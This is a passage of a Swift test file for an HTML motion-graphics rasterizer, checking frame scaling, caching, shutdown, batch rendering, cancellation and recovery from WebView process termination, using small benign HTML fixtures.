        #expect(!HTMLMotionImageNormalizer.matchesExactRGBAContract(bgraImage, width: 32, height: 24))

        let normalized = try await HTMLMotionImageNormalizer.normalize(bgraImage, width: 32, height: 24)
        #expect(normalized !== bgraImage)
        #expect(normalized.width == 32)
        #expect(normalized.height == 24)
        #expect(HTMLMotionImageNormalizer.matchesExactRGBAContract(normalized, width: 32, height: 24))
    }

    @Test("rasterizer outputScale captures preview-sized bitmap while preserving logical CSS layout")
    func rasterizerOutputScaleProducesScaledBitmap() async throws {
        let rasterizer = HTMLMotionRasterizer(maxCacheEntries: 16, quantizationFPS: 60.0, maxPoolSize: 1)
        let logicalCanvas = CGSize(width: 1280, height: 720)
        let payload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.titleCardID,
            parameters: [
                "title": .string("Preview Scaled"),
                "subtitle": .string("Half Resolution"),
                "alignment": .string("center"),
            ],
            rect: .fullFrame
        )

        let scaledFrame = try await rasterizer.renderFrame(
            payload: payload,
            localTime: 1.2,
            duration: 3.5,
            canvasSize: logicalCanvas,
            outputScale: 0.5
        )
        #expect(scaledFrame.extent.width == 640)
        #expect(scaledFrame.extent.height == 360)

        let stats = await rasterizer.stats()
        #expect(stats.cachedFrameCount == 1)
        #expect(stats.cachedBytes == 640 * 360 * 4)

        let rgba = try renderToRGBABytes(scaledFrame, width: 640, height: 360)
        let cornerAlpha = alphaAt(x: 4, y: 4, width: 640, rgba: rgba)
        let centerAlpha = alphaAt(x: 320, y: 180, width: 640, rgba: rgba)
        #expect(cornerAlpha == 0)
        #expect(centerAlpha > 180)

        await rasterizer.shutdown()
    }

    @Test("rasterizer caches PreparedHTMLTemplate and invalidates custom HTML by content hash")
    func rasterizerTemplatePreparationCachingAndInvalidation() async throws {
        let rasterizer = HTMLMotionRasterizer(
            maxCacheEntries: 16,
            maxCacheBytes: 16 * 1024 * 1024,
            quantizationFPS: 60.0,
            maxPoolSize: 1
        )
        let canvasSize = CGSize(width: 200, height: 100)

        let customHTMLv1 = """
        <!DOCTYPE html>
        <html>
        <head><style>html,body{margin:0;background:transparent;}</style></head>
        <body><div style="width:100px;height:50px;background:#22aa44;">v1</div></body>
        </html>
        """
        let customHTMLv2 = """
        <!DOCTYPE html>
        <html>
        <head><style>html,body{margin:0;background:transparent;}</style></head>
        <body><div style="width:100px;height:50px;background:#aa2244;">v2</div></body>
        </html>
        """

        let payloadV1 = HTMLOverlayPayload(
            templateID: "custom-same-id",
            customHTMLContent: customHTMLv1,
            rect: .fullFrame
        )
        let payloadV2 = HTMLOverlayPayload(
            templateID: "custom-same-id",
            customHTMLContent: customHTMLv2,
            rect: .fullFrame
        )

        _ = try await rasterizer.renderFrame(payload: payloadV1, localTime: 0.0, duration: 2.0, canvasSize: canvasSize)
        #expect(await rasterizer.templatePreparationCount() == 1)

        // Different time with same custom HTML reuses prepared template (no re-validation/re-parse).
        _ = try await rasterizer.renderFrame(payload: payloadV1, localTime: 0.5, duration: 2.0, canvasSize: canvasSize)
        #expect(await rasterizer.templatePreparationCount() == 1)

        // Same templateID but modified custom HTML content MUST invalidate by content hash.
        _ = try await rasterizer.renderFrame(payload: payloadV2, localTime: 0.5, duration: 2.0, canvasSize: canvasSize)
        #expect(await rasterizer.templatePreparationCount() == 2)

        // Memory pressure clears cached bytes and frames.
        let statsBeforePressure = await rasterizer.stats()
        #expect(statsBeforePressure.cachedFrameCount == 3)
        #expect(statsBeforePressure.cachedBytes > 0)

        await rasterizer.simulateMemoryPressureForTesting()
        let statsAfterPressure = await rasterizer.stats()
        #expect(statsAfterPressure.cachedFrameCount == 0)
        #expect(statsAfterPressure.cachedBytes == 0)

        await rasterizer.shutdown()
    }

    @Test("shutdown clears caches permanently and rejects subsequent renders")
    func rasterizerShutdownIsPermanent() async throws {
        let rasterizer = HTMLMotionRasterizer(
            maxCacheEntries: 8,
            maxCacheBytes: 16 * 1024 * 1024,
            quantizationFPS: 60.0,
            maxPoolSize: 1
        )
        let payload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.titleCardID,
            rect: .fullFrame
        )

        let rendered = try await rasterizer.renderFrame(
            payload: payload,
            localTime: 1.0,
            duration: 3.5,
            canvasSize: CGSize(width: 240, height: 135)
        )
        let beforeShutdown = await rasterizer.stats()
        #expect(beforeShutdown.cachedFrameCount == 1)
        // Zero-copy IOSurface-backed BGRA8 snapshots may have 64-byte row-stride alignment
        // (e.g. 1024 bytes/row instead of 960), so match the actual underlying CGImage byte count.
        if let cgImage = rendered.cgImage {
            #expect(beforeShutdown.cachedBytes == cgImage.bytesPerRow * cgImage.height)
        }
        #expect(beforeShutdown.cachedBytes >= 240 * 135 * 4)

        await rasterizer.shutdown()

        let afterShutdown = await rasterizer.stats()
        #expect(afterShutdown.cachedFrameCount == 0)
        #expect(afterShutdown.cachedBytes == 0)

        await #expect(throws: HTMLMotionRasterizerError.rasterizerShutDown) {
            _ = try await rasterizer.renderFrame(
                payload: payload,
                localTime: 1.0,
                duration: 3.5,
                canvasSize: CGSize(width: 240, height: 135)
            )
        }
        #expect(await rasterizer.activeSlotCountForTesting() == 0)
    }

    @Test("shutdown during offline rule compilation prevents stale task from creating a WebView slot")
    func shutdownDuringRuleCompilationPreventsSlotCreation() async throws {
        final class CompilerGate: @unchecked Sendable {
            private let state = OSAllocatedUnfairLock<(
                entered: CheckedContinuation<Void, Never>?,
                didEnter: Bool,
                resume: CheckedContinuation<Void, Never>?,
                canResume: Bool
            )>(initialState: (nil, false, nil, false))

            func markEnteredAndWait() async {
                let enteredToResume: CheckedContinuation<Void, Never>? = state.withLock { s in
                    s.didEnter = true
                    let cont = s.entered
                    s.entered = nil
                    return cont
                }
                enteredToResume?.resume()

                await withCheckedContinuation { continuation in
                    let resumeNow = state.withLock { s -> Bool in
                        if s.canResume {
                            return true
                        }
                        s.resume = continuation
                        return false
                    }
                    if resumeNow {
                        continuation.resume()
                    }
                }
            }

            func waitUntilEntered() async {
                await withCheckedContinuation { continuation in
                    let alreadyEntered = state.withLock { s -> Bool in
                        if s.didEnter { return true }
                        s.entered = continuation
                        return false
                    }
                    if alreadyEntered {
                        continuation.resume()
                    }
                }
            }

            func allowCompletion() {
                let toResume: CheckedContinuation<Void, Never>? = state.withLock { s in
                    s.canResume = true
                    let cont = s.resume
                    s.resume = nil
                    return cont
                }
                toResume?.resume()
            }
        }

        let gate = CompilerGate()
        let rasterizer = HTMLMotionRasterizer(
            maxCacheEntries: 8,
            maxCacheBytes: 8 * 1024 * 1024,
            quantizationFPS: 60.0,
            maxPoolSize: 1,
            offlineRuleListCompiler: {
                await gate.markEnteredAndWait()
                return try await HTMLMotionValidator.compileOfflineContentRuleList()
            }
        )
        let payload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.titleCardID,
            rect: .fullFrame
        )

        let staleRender = Task {
            try await rasterizer.renderFrame(
                payload: payload,
                localTime: 0.5,
                duration: 2.0,
                canvasSize: CGSize(width: 200, height: 100)
            )
        }

        await gate.waitUntilEntered()
        // Shut down while rule compilation is still in progress.
        await rasterizer.shutdown()
        gate.allowCompletion()

        await #expect(throws: HTMLMotionRasterizerError.rasterizerShutDown) {
            _ = try await staleRender.value
        }
        // Stale task MUST NOT have created any WebView slot after shutdown().
        #expect(await rasterizer.activeSlotCountForTesting() == 0)
    }

    @Test("cancelling a queued slotWaiter exits immediately with CancellationError without stealing the released slot")
    func cancellingQueuedSlotWaiterDoesNotStealSlot() async throws {
        let waiterEnqueuedCount = OSAllocatedUnfairLock(initialState: 0)
        let rasterizer = HTMLMotionRasterizer(
            maxCacheEntries: 16,
            maxCacheBytes: 16 * 1024 * 1024,
            quantizationFPS: 60.0,
            maxPoolSize: 1,
            offlineRuleListCompiler: {
                try await HTMLMotionValidator.compileOfflineContentRuleList()
            },
            onSlotWaiterEnqueued: {
                waiterEnqueuedCount.withLock { $0 += 1 }
            }
        )

        // Template whose settle() holds the single pool slot briefly so queued waiters reliably enqueue.
        let slowHTML = """
        <!DOCTYPE html>
        <html>
        <head><style>html,body{margin:0;background:transparent;}</style></head>
        <body>
          <div style="width:80px;height:40px;background:#3366cc;">slow</div>
          <script>
            window.capso = {
              applyParams: function() {},
              seek: function() {},
              settle: function() { return new Promise(function(resolve) { setTimeout(function() { resolve(true); }, 250); }); }
            };
          </script>
        </body>
        </html>
        """
        let payload = HTMLOverlayPayload(
            templateID: "slow-waiter-test",
            customHTMLContent: slowHTML,
            rect: .fullFrame
        )
        let canvasSize = CGSize(width: 120, height: 60)

        // Warm up rule list compilation first so the three renders immediately contend on the 1-slot pool.
        _ = try await rasterizer.renderFrame(payload: payload, localTime: 0.0, duration: 5.0, canvasSize: canvasSize)

        let renderA = Task {
            try await rasterizer.renderFrame(payload: payload, localTime: 1.0, duration: 5.0, canvasSize: canvasSize)
        }
        // Let renderA acquire the single slot.
        try await Task.sleep(for: .milliseconds(30))

        let renderB = Task {
            try await rasterizer.renderFrame(payload: payload, localTime: 2.0, duration: 5.0, canvasSize: canvasSize)
        }
        let renderC = Task {
            try await rasterizer.renderFrame(payload: payload, localTime: 3.0, duration: 5.0, canvasSize: canvasSize)
        }

        // Wait until both B and C have enqueued in `slotWaiters`.
        let deadline = Date(timeIntervalSinceNow: 3.0)
        while waiterEnqueuedCount.withLock({ $0 }) < 2 && Date() < deadline {
            try await Task.sleep(for: .milliseconds(10))
        }
        #expect(waiterEnqueuedCount.withLock { $0 } >= 2)

        // Cancel renderB while renderA still holds the slot.
        renderB.cancel()

        await #expect(throws: CancellationError.self) {
            _ = try await renderB.value
        }

        // Both renderA and renderC must succeed cleanly, with renderC receiving the released slot.
        let imageA = try await renderA.value
        let imageC = try await renderC.value
        #expect(Int(imageA.extent.width) == 120)
        #expect(Int(imageC.extent.width) == 120)
        #expect(await rasterizer.pendingSlotWaiterCountForTesting() == 0)

        await rasterizer.shutdown()
    }

    // MARK: - Phase 3: Synchronous Lock-Guarded cachedFrame + Batch Frame-Strip Pre-Render

    @Test("cachedFrame returns nil on miss, hits synchronously off-MainActor, respects scale/params/shutdown")
    func synchronousCachedFrameFastPath() async throws {
        let rasterizer = HTMLMotionRasterizer(maxCacheEntries: 32, quantizationFPS: 60.0, maxPoolSize: 1)
        let canvasSize = CGSize(width: 400, height: 225)
        let payload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.titleCardID,
            parameters: [
                "title": .string("Sync Hit"),
                "subtitle": .string("Zero MainActor Hop"),
                "alignment": .string("center"),
            ],
            rect: .fullFrame
        )

        // 1. Cache miss returns nil synchronously without creating a slot or counting a raster miss.
        #expect(rasterizer.cachedFrame(payload: payload, localTime: 1.0, duration: 3.5, canvasSize: canvasSize) == nil)
        let statsAfterMissProbe = await rasterizer.stats()
        #expect(statsAfterMissProbe.cacheHits == 0)
        #expect(statsAfterMissProbe.cacheMisses == 0)
        #expect(statsAfterMissProbe.snapshotCount == 0)
        #expect(await rasterizer.activeSlotCountForTesting() == 0)

        // 2. Render at 1.0x and 0.5x outputScale.
        let fullFrame = try await rasterizer.renderFrame(
            payload: payload,
            localTime: 1.0,
            duration: 3.5,
            canvasSize: canvasSize,
            outputScale: 1.0
        )
        let halfFrame = try await rasterizer.renderFrame(
            payload: payload,
            localTime: 1.0,
            duration: 3.5,
            canvasSize: canvasSize,
            outputScale: 0.5
        )
        #expect(fullFrame.extent.width == 400)
        #expect(halfFrame.extent.width == 200)

        // 3. Probe synchronously from a detached background thread (proving zero MainActor requirement).
        let detachedWidths: (CGFloat?, CGFloat?, CGFloat?, CGFloat?) = await Task.detached {
            let hitFull = rasterizer.cachedFrame(
                payload: payload,
                localTime: 1.001, // same 1/60s bucket as 1.0
                duration: 3.5,
                canvasSize: canvasSize,
                outputScale: 1.0
            )
            let hitHalf = rasterizer.cachedFrame(
                payload: payload,
                localTime: 1.0,
                duration: 3.5,
                canvasSize: canvasSize,
                outputScale: 0.5
            )
            let missQuarter = rasterizer.cachedFrame(
                payload: payload,
                localTime: 1.0,
                duration: 3.5,
                canvasSize: canvasSize,
                outputScale: 0.25
            )
            var alteredPayload = payload
            alteredPayload.parameters["title"] = .string("Different Title")
            let missParams = rasterizer.cachedFrame(
                payload: alteredPayload,
                localTime: 1.0,
                duration: 3.5,
                canvasSize: canvasSize,
                outputScale: 1.0
            )
            return (
                hitFull?.extent.width,
                hitHalf?.extent.width,
                missQuarter?.extent.width,
                missParams?.extent.width
            )
        }.value

        #expect(detachedWidths.0 == 400)
        #expect(detachedWidths.1 == 200)
        #expect(detachedWidths.2 == nil)
        #expect(detachedWidths.3 == nil)

        // 4. Verify hit stats increased with zero extra snapshots.
        let statsAfterSyncHits = await rasterizer.stats()
        #expect(statsAfterSyncHits.cacheHits == 2)
        #expect(statsAfterSyncHits.snapshotCount == 2)

        // 5. Memory pressure invalidates cachedFrame immediately.
        await rasterizer.simulateMemoryPressureForTesting()
        #expect(rasterizer.cachedFrame(payload: payload, localTime: 1.0, duration: 3.5, canvasSize: canvasSize) == nil)

        // 6. Re-warm with custom HTML, confirm hit, then confirm shutdown invalidates cachedFrame immediately.
        let customHTML = """
        <!DOCTYPE html>
        <html>
        <head><style>html,body{margin:0;background:transparent;}</style></head>
        <body><div style="width:100px;height:50px;background:#1188cc;">custom</div></body>
        </html>
        """
        let customPayload = HTMLOverlayPayload(
            templateID: "custom-sync-test",
            customHTMLContent: customHTML,
            rect: .fullFrame
        )
        _ = try await rasterizer.renderFrame(payload: customPayload, localTime: 0.5, duration: 2.0, canvasSize: canvasSize)
        #expect(rasterizer.cachedFrame(payload: customPayload, localTime: 0.5, duration: 2.0, canvasSize: canvasSize) != nil)

        await rasterizer.shutdown()
        #expect(rasterizer.cachedFrame(payload: customPayload, localTime: 0.5, duration: 2.0, canvasSize: canvasSize) == nil)
    }

    @Test("batch renderFrames and prewarmFrames match single-frame pixels, skip cached, and deduplicate buckets")
    func batchRenderFramesAndPrewarmParity() async throws {
        let batchRasterizer = HTMLMotionRasterizer(maxCacheEntries: 64, quantizationFPS: 60.0, maxPoolSize: 1)
        let singleRasterizer = HTMLMotionRasterizer(maxCacheEntries: 64, quantizationFPS: 60.0, maxPoolSize: 1)
        let canvasSize = CGSize(width: 320, height: 180)
        let payload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.titleCardID,
            parameters: [
                "title": .string("Batch Strip"),
                "subtitle": .string("Deterministic"),
                "alignment": .string("center"),
            ],
            rect: .fullFrame
        )

        // Empty strip returns [] without allocating any WebView slot.
        let empty = try await batchRasterizer.renderFrames(
            payload: payload,
            localTimes: [],
            duration: 3.5,
            canvasSize: canvasSize
        )
        #expect(empty.isEmpty)
        #expect(await batchRasterizer.activeSlotCountForTesting() == 0)

        // Prewarm 3 frames first (0.0, 0.5, 1.0).
        try await batchRasterizer.prewarmFrames(
            payload: payload,
            localTimes: [0.0, 0.5, 1.0],
            duration: 3.5,
            canvasSize: canvasSize
        )
        let statsAfterPrewarm = await batchRasterizer.stats()
        #expect(statsAfterPrewarm.snapshotCount == 3)
        #expect(statsAfterPrewarm.cachedFrameCount == 3)
        #expect(await batchRasterizer.activeSlotCountForTesting() == 1)

        // Every prewarmed frame must now hit synchronously via cachedFrame.
        for t in [0.0, 0.5, 1.0] {
            let cached = batchRasterizer.cachedFrame(
                payload: payload,
                localTime: t,
                duration: 3.5,
                canvasSize: canvasSize
            )
            #expect(cached != nil, "Prewarmed frame at t=\(t) must hit cachedFrame synchronously")
        }

        // Now request a partially-cached strip with a duplicate quantization bucket:
        // 0.0 (cached), 0.5 (cached), 1.001 (same bucket as 1.0 -> cached), 1.5 (new), 1.501 (same bucket as 1.5 -> deduped), 2.0 (new).
        let stripTimes: [TimeInterval] = [0.0, 0.5, 1.001, 1.5, 1.501, 2.0]
        let stripFrames = try await batchRasterizer.renderFrames(
            payload: payload,
            localTimes: stripTimes,
            duration: 3.5,
            canvasSize: canvasSize
        )
        #expect(stripFrames.count == stripTimes.count)

        let statsAfterStrip = await batchRasterizer.stats()
        // Only 2 new unique buckets (1.5 and 2.0) should have been snapshotted (3 + 2 = 5).
        #expect(statsAfterStrip.snapshotCount == 5)
        #expect(statsAfterStrip.cachedFrameCount == 5)

        // Pixel-for-pixel parity against independent single-frame renderFrame calls.
        for (idx, t) in [0.0, 1.5, 2.0].enumerated() {
            let batchIndex = idx == 0 ? 0 : (idx == 1 ? 3 : 5)
            let reference = try await singleRasterizer.renderFrame(
                payload: payload,
                localTime: t,
                duration: 3.5,
                canvasSize: canvasSize
            )
            let batchBytes = try renderToRGBABytes(stripFrames[batchIndex], width: 320, height: 180)
            let refBytes = try renderToRGBABytes(reference, width: 320, height: 180)
            let diff = meanAbsolutePixelDifference(batchBytes, refBytes)
            #expect(diff < 0.01, "Batch frame at t=\(t) must match single-frame output, got diff=\(diff)")
        }

        // Fully-cached strip must return all frames with 0 new snapshots.
        let fullyCached = try await batchRasterizer.renderFrames(
            payload: payload,
            localTimes: stripTimes,
            duration: 3.5,
            canvasSize: canvasSize
        )
        #expect(fullyCached.count == stripTimes.count)
        let statsAfterFullHit = await batchRasterizer.stats()
        #expect(statsAfterFullHit.snapshotCount == 5)

        await batchRasterizer.shutdown()
        await singleRasterizer.shutdown()

        await #expect(throws: HTMLMotionRasterizerError.rasterizerShutDown) {
            _ = try await batchRasterizer.renderFrames(
                payload: payload,
                localTimes: [0.0, 0.5],
                duration: 3.5,
                canvasSize: canvasSize
            )
        }
        await #expect(throws: HTMLMotionRasterizerError.rasterizerShutDown) {
            try await batchRasterizer.prewarmFrames(
                payload: payload,
                localTimes: [0.0, 0.5],
                duration: 3.5,
                canvasSize: canvasSize
            )
        }
    }

    private final class OneShotSignal: @unchecked Sendable {
        private let state = OSAllocatedUnfairLock<(fired: Bool, continuation: CheckedContinuation<Void, Never>?)>(
            initialState: (false, nil)
        )

        func signal() {
            let cont = state.withLock { s -> CheckedContinuation<Void, Never>? in
                guard !s.fired else { return nil }
                s.fired = true
                let c = s.continuation
                s.continuation = nil
                return c
            }
            cont?.resume()
        }

        func wait() async {
            await withCheckedContinuation { (continuation: CheckedContinuation<Void, Never>) in
                let alreadyFired = state.withLock { s -> Bool in
                    if s.fired { return true }
                    s.continuation = continuation
                    return false
                }
                if alreadyFired {
                    continuation.resume()
                }
            }
        }
    }

    @Test("batch renderFrames supports mid-strip cancellation cleanly and releases pooled slot")
    func batchRenderFramesSupportsCancellation() async throws {
        let firstFrameOrExit = OneShotSignal()
        let rasterizer = HTMLMotionRasterizer(
            maxCacheEntries: 32,
            quantizationFPS: 60.0,
            maxPoolSize: 1,
            onStripFrameCaptured: { completedCount in
                guard completedCount == 1 else { return }
                firstFrameOrExit.signal()
            }
        )
        let slowHTML = """
        <!DOCTYPE html>
        <html>
        <head><style>html,body{margin:0;background:transparent;}</style></head>
        <body>
          <div style="width:100px;height:50px;background:#338844;">strip</div>
          <script>
            window.capso = {
              applyParams: function() {},
              seek: function() {},
              settle: function() { return new Promise(function(resolve) { setTimeout(function() { resolve(true); }, 60); }); }
            };
          </script>
        </body>
        </html>
        """
        let payload = HTMLOverlayPayload(
            templateID: "slow-batch-cancel",
            customHTMLContent: slowHTML,
            rect: .fullFrame
        )
        let canvasSize = CGSize(width: 160, height: 90)
        let times = (0..<20).map { Double($0) * 0.2 }

        let batchTask = Task {
            defer { firstFrameOrExit.signal() }
            return try await rasterizer.renderFrames(
                payload: payload,
                localTimes: times,
                duration: 5.0,
                canvasSize: canvasSize
            )
        }

        await firstFrameOrExit.wait()
        batchTask.cancel()

        await #expect(throws: CancellationError.self) {
            _ = try await batchTask.value
        }

        let statsAfterCancel = await rasterizer.stats()
        #expect(
            statsAfterCancel.snapshotCount >= 1 && statsAfterCancel.snapshotCount < times.count,
            "Cancelled batch must capture at least 1 frame and stop before all \(times.count) frames, got \(statsAfterCancel.snapshotCount)"
        )
        #expect(await rasterizer.pendingSlotWaiterCountForTesting() == 0)

        // Rasterizer remains healthy and slot is released for subsequent renders.
        let followUp = try await rasterizer.renderFrame(
            payload: payload,
            localTime: 3.8,
            duration: 5.0,
            canvasSize: canvasSize
        )
        #expect(Int(followUp.extent.width) == 160)

        await rasterizer.shutdown()
    }

    @Test("batch renderFrames pre-first-frame failure wakes continuation promptly and surfaces error")
    func batchRenderFramesPreFirstFrameFailureSurfacesErrorPromptly() async throws {
        let firstFrameOrExit = OneShotSignal()
        let capturedCount = OSAllocatedUnfairLock(initialState: 0)
        let rasterizer = HTMLMotionRasterizer(
            maxCacheEntries: 32,
            quantizationFPS: 60.0,
            maxPoolSize: 1,
            onStripFrameCaptured: { completedCount in
                capturedCount.withLock { $0 = completedCount }
                if completedCount == 1 {
                    firstFrameOrExit.signal()
                }
            }
        )
        let failingHTML = """
        <!DOCTYPE html>
        <html>
        <head><style>html,body{margin:0;background:transparent;}</style></head>
        <body>
          <script>
            window.capso = {
              applyParams: function() { throw new Error('pre-first-frame applyParams failure'); },
              seek: function() {}
            };
          </script>
        </body>
        </html>
        """
        let payload = HTMLOverlayPayload(
            templateID: "failing-before-first-frame",
            customHTMLContent: failingHTML,
            rect: .fullFrame
        )
        let canvasSize = CGSize(width: 160, height: 90)
        let times = [0.0, 0.5, 1.0]

        let batchTask = Task {
            defer { firstFrameOrExit.signal() }
            return try await rasterizer.renderFrames(
                payload: payload,
                localTimes: times,
                duration: 2.0,
                canvasSize: canvasSize
            )
        }

        // Must wake immediately when batchTask fails before capturing any frame (never hang).
        await firstFrameOrExit.wait()

        await #expect(throws: HTMLMotionRasterizerError.self) {
            _ = try await batchTask.value
        }
        #expect(capturedCount.withLock { $0 } == 0)
        #expect(await rasterizer.pendingSlotWaiterCountForTesting() == 0)

        await rasterizer.shutdown()
    }

    @Test("failed seek after applyParams invalidates slot appliedParamsHash so prior params re-apply cleanly")
    func failedSeekInvalidatesAppliedParamsHash() async throws {
        let rasterizer = HTMLMotionRasterizer(maxCacheEntries: 32, quantizationFPS: 60.0, maxPoolSize: 1)
        let html = """
        <!DOCTYPE html>
        <html>
        <head>
          <script id="capso-params" type="application/json">
            [{ "key": "color", "label": "Color", "kind": "text", "defaultValue": "red" }]
          </script>
          <style>html,body{margin:0;width:100%;height:100%;background:transparent;}#box{width:100%;height:100%;}</style>
        </head>
        <body>
          <div id="box"></div>
          <script>
            var currentColor = 'red';
            window.capsoOnParams = function(params) {
              currentColor = params.color || 'red';
              document.getElementById('box').style.backgroundColor = (currentColor === 'blue') ? 'rgb(0,0,255)' : 'rgb(255,0,0)';
            };
            window.capsoOnSeek = function(t, d) {
              if (currentColor === 'blue' && Math.abs(t - 0.5) < 0.02) {
                throw new Error('simulated seek failure after DOM mutation');
              }
            };
          </script>
        </body>
        </html>
        """
        let canvasSize = CGSize(width: 64, height: 64)
        let redPayload = HTMLOverlayPayload(
            templateID: "param-invalidation-test",
            customHTMLContent: html,
            parameters: ["color": .string("red")],
            rect: .fullFrame
        )
        let bluePayload = HTMLOverlayPayload(
            templateID: "param-invalidation-test",
            customHTMLContent: html,
            parameters: ["color": .string("blue")],
            rect: .fullFrame
        )

        // 1. Render red at t = 0.0 -> slot caches appliedParamsHash = hash(red)
        let redFrame0 = try await rasterizer.renderFrame(
            payload: redPayload,
            localTime: 0.0,
            duration: 2.0,
            canvasSize: canvasSize
        )
        let rgba0 = try renderToRGBABytes(redFrame0, width: 64, height: 64)
        let centerIdx = (32 * 64 + 32) * 4
        #expect(rgba0[centerIdx] > 200 && rgba0[centerIdx + 2] < 50, "Expected red pixel on initial render")

        // 2. Render blue at t = 0.5 -> applyParams mutates DOM to blue, then seek throws
        await #expect(throws: HTMLMotionRasterizerError.self) {
            _ = try await rasterizer.renderFrame(
                payload: bluePayload,
                localTime: 0.5,
                duration: 2.0,
                canvasSize: canvasSize
            )
        }

        // 3. Render red again at an uncached timestamp t = 1.0 on the same pooled slot.
        // Slot must NOT assume appliedParamsHash is still red; it must re-apply red over the mutated blue DOM.
        let redFrame1 = try await rasterizer.renderFrame(
            payload: redPayload,
            localTime: 1.0,
            duration: 2.0,
            canvasSize: canvasSize
        )
        let rgba1 = try renderToRGBABytes(redFrame1, width: 64, height: 64)
        let recoveredRed = rgba1[centerIdx]
        let recoveredBlue = rgba1[centerIdx + 2]
        #expect(
            recoveredRed > 200 && recoveredBlue < 50,
            "Expected red pixel after recovering from failed blue seek, got R=\(recoveredRed) B=\(recoveredBlue)"
        )

        await rasterizer.shutdown()
    }

    @Test("prewarmFrames streams into cacheStore and enforces maxCacheBytes budget on every frame")
    func prewarmFramesEnforcesMaxCacheBytesAtEveryStep() async throws {
        let canvasSize = CGSize(width: 160, height: 90)
        // Each 160x90 RGBA8/BGRA8 frame is 160 * 90 * 4 = 57,600 bytes.
        // Allow at most 3 frames in cache while prewarming 10 unique frames.
        let frameBytes = 160 * 90 * 4
        let maxCacheBytes = frameBytes * 3
        let stepObservations = OSAllocatedUnfairLock<[(step: Int, snapshots: Int, cachedFrames: Int, cachedBytes: Int)]>(
            initialState: []
        )
        let rasterizerRef = OSAllocatedUnfairLock<HTMLMotionRasterizer?>(initialState: nil)

        let rasterizer = HTMLMotionRasterizer(
            maxCacheEntries: 64,
            maxCacheBytes: maxCacheBytes,
            quantizationFPS: 60.0,
            maxPoolSize: 1,
            onStripFrameCaptured: { completedCount in
                guard let r = rasterizerRef.withLock({ $0 }) else { return }
                let snap = r.statsSnapshotForTesting()
                stepObservations.withLock {
                    $0.append((completedCount, snap.snapshotCount, snap.cachedFrameCount, snap.cachedBytes))
                }
            }
        )
        rasterizerRef.withLock { $0 = rasterizer }

        let payload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.titleCardID,
            parameters: ["title": .string("Byte Cap Prewarm")],
            rect: .fullFrame
        )
        let times = (0..<10).map { Double($0) * 0.25 }

        try await rasterizer.prewarmFrames(
            payload: payload,
            localTimes: times,
            duration: 3.0,
            canvasSize: canvasSize
        )

        let observations = stepObservations.withLock { $0 }
        #expect(observations.count == times.count)
        for obs in observations {
            // Streaming insertion: snapshotCount advances on every single frame (not deferred to end),
            // and cachedBytes / cachedFrameCount stay strictly within the LRU byte budget at every step.
            #expect(obs.snapshots == obs.step, "Expected streaming store at step \(obs.step), got snapshotCount=\(obs.snapshots)")
            #expect(obs.cachedBytes <= maxCacheBytes, "Step \(obs.step) cachedBytes \(obs.cachedBytes) exceeded budget \(maxCacheBytes)")
            #expect(obs.cachedFrames <= 3, "Step \(obs.step) cachedFrames \(obs.cachedFrames) exceeded 3-frame byte budget")
        }

        let stats = await rasterizer.stats()
        #expect(stats.snapshotCount == times.count)
        #expect(stats.cachedBytes <= maxCacheBytes)
        #expect(stats.cachedFrameCount <= 3)
        // Most recent frames should be resident while earliest frames were evicted during streaming prewarm.
        #expect(rasterizer.cachedFrame(payload: payload, localTime: times.first!, duration: 3.0, canvasSize: canvasSize) == nil)
        #expect(rasterizer.cachedFrame(payload: payload, localTime: times.last!, duration: 3.0, canvasSize: canvasSize) != nil)

        rasterizerRef.withLock { $0 = nil }
        await rasterizer.shutdown()
    }

    @Test("webViewWebContentProcessDidTerminate resets slot state and next render recovers cleanly")
    func webContentProcessTerminationResetsSlotAndRecovers() async throws {
        let rasterizer = HTMLMotionRasterizer(maxCacheEntries: 16, quantizationFPS: 60.0, maxPoolSize: 1)
        let canvasSize = CGSize(width: 240, height: 135)
        let payload = HTMLOverlayPayload(
            templateID: BuiltInMotionTemplates.titleCardID,
            parameters: ["title": .string("Jetsam Recovery"), "alignment": .string("center")],
            rect: .fullFrame
        )

        let before = try await rasterizer.renderFrame(
            payload: payload,
            localTime: 1.0,
            duration: 3.0,
            canvasSize: canvasSize
        )
        #expect(Int(before.extent.width) == 240)

        await rasterizer.simulateWebContentProcessTerminationForTesting()

        // Next render at an uncached timestamp must reload HTML & re-apply params without error.
        let after = try await rasterizer.renderFrame(
            payload: payload,
            localTime: 1.5,
            duration: 3.0,
            canvasSize: canvasSize
        )
        #expect(Int(after.extent.width) == 240)
        #expect(Int(after.extent.height) == 135)
        let rgba = try renderToRGBABytes(after, width: 240, height: 135)
        let centerAlpha = alphaAt(x: 120, y: 67, width: 240, rgba: rgba)
        #expect(centerAlpha > 150, "Expected rendered title card after WebContent process termination recovery")

        await rasterizer.shutdown()
    }

    @Test("HTMLFrameRasterizing default implementations preserve compatibility for minimal actor conformers")
    func protocolDefaultsPreserveExternalConformerCompatibility() async throws {
        actor MinimalActorRasterizer: HTMLFrameRasterizing {
            private(set) var callCount = 0

            func renderFrame(
                payload: HTMLOverlayPayload,
                localTime: TimeInterval,
                duration: TimeInterval,
                canvasSize: CGSize
            ) async throws -> CIImage {
                callCount += 1
                return CIImage(color: .red).cropped(to: CGRect(origin: .zero, size: canvasSize))
            }
        }

        let minimal = MinimalActorRasterizer()
        let existential: any HTMLFrameRasterizing = minimal
        let payload = HTMLOverlayPayload(templateID: BuiltInMotionTemplates.titleCardID)
        let canvas = CGSize(width: 100, height: 50)

        #expect(existential.cachedFrame(payload: payload, localTime: 0.5, duration: 2.0, canvasSize: canvas) == nil)
        #expect(existential.cachedFrame(payload: payload, localTime: 0.5, duration: 2.0, canvasSize: canvas, outputScale: 0.5) == nil)

        let frames = try await existential.renderFrames(
            payload: payload,
            localTimes: [0.0, 0.5, 1.0],
            duration: 2.0,
            canvasSize: canvas
        )
        #expect(frames.count == 3)
        #expect(await minimal.callCount == 3)

        try await existential.prewarmFrames(
            payload: payload,
            localTimes: [1.5, 2.0],
            duration: 2.0,
            canvasSize: canvas,
            outputScale: 0.5
        )
        #expect(await minimal.callCount == 5)
    }

    @Test("HTMLMotionValidator distinguishes HTML RCDATA from SVG foreign content & integration points in O(N)")
    func validatorHandlesSVGIntegrationPointsAndBoundedRawtext() {
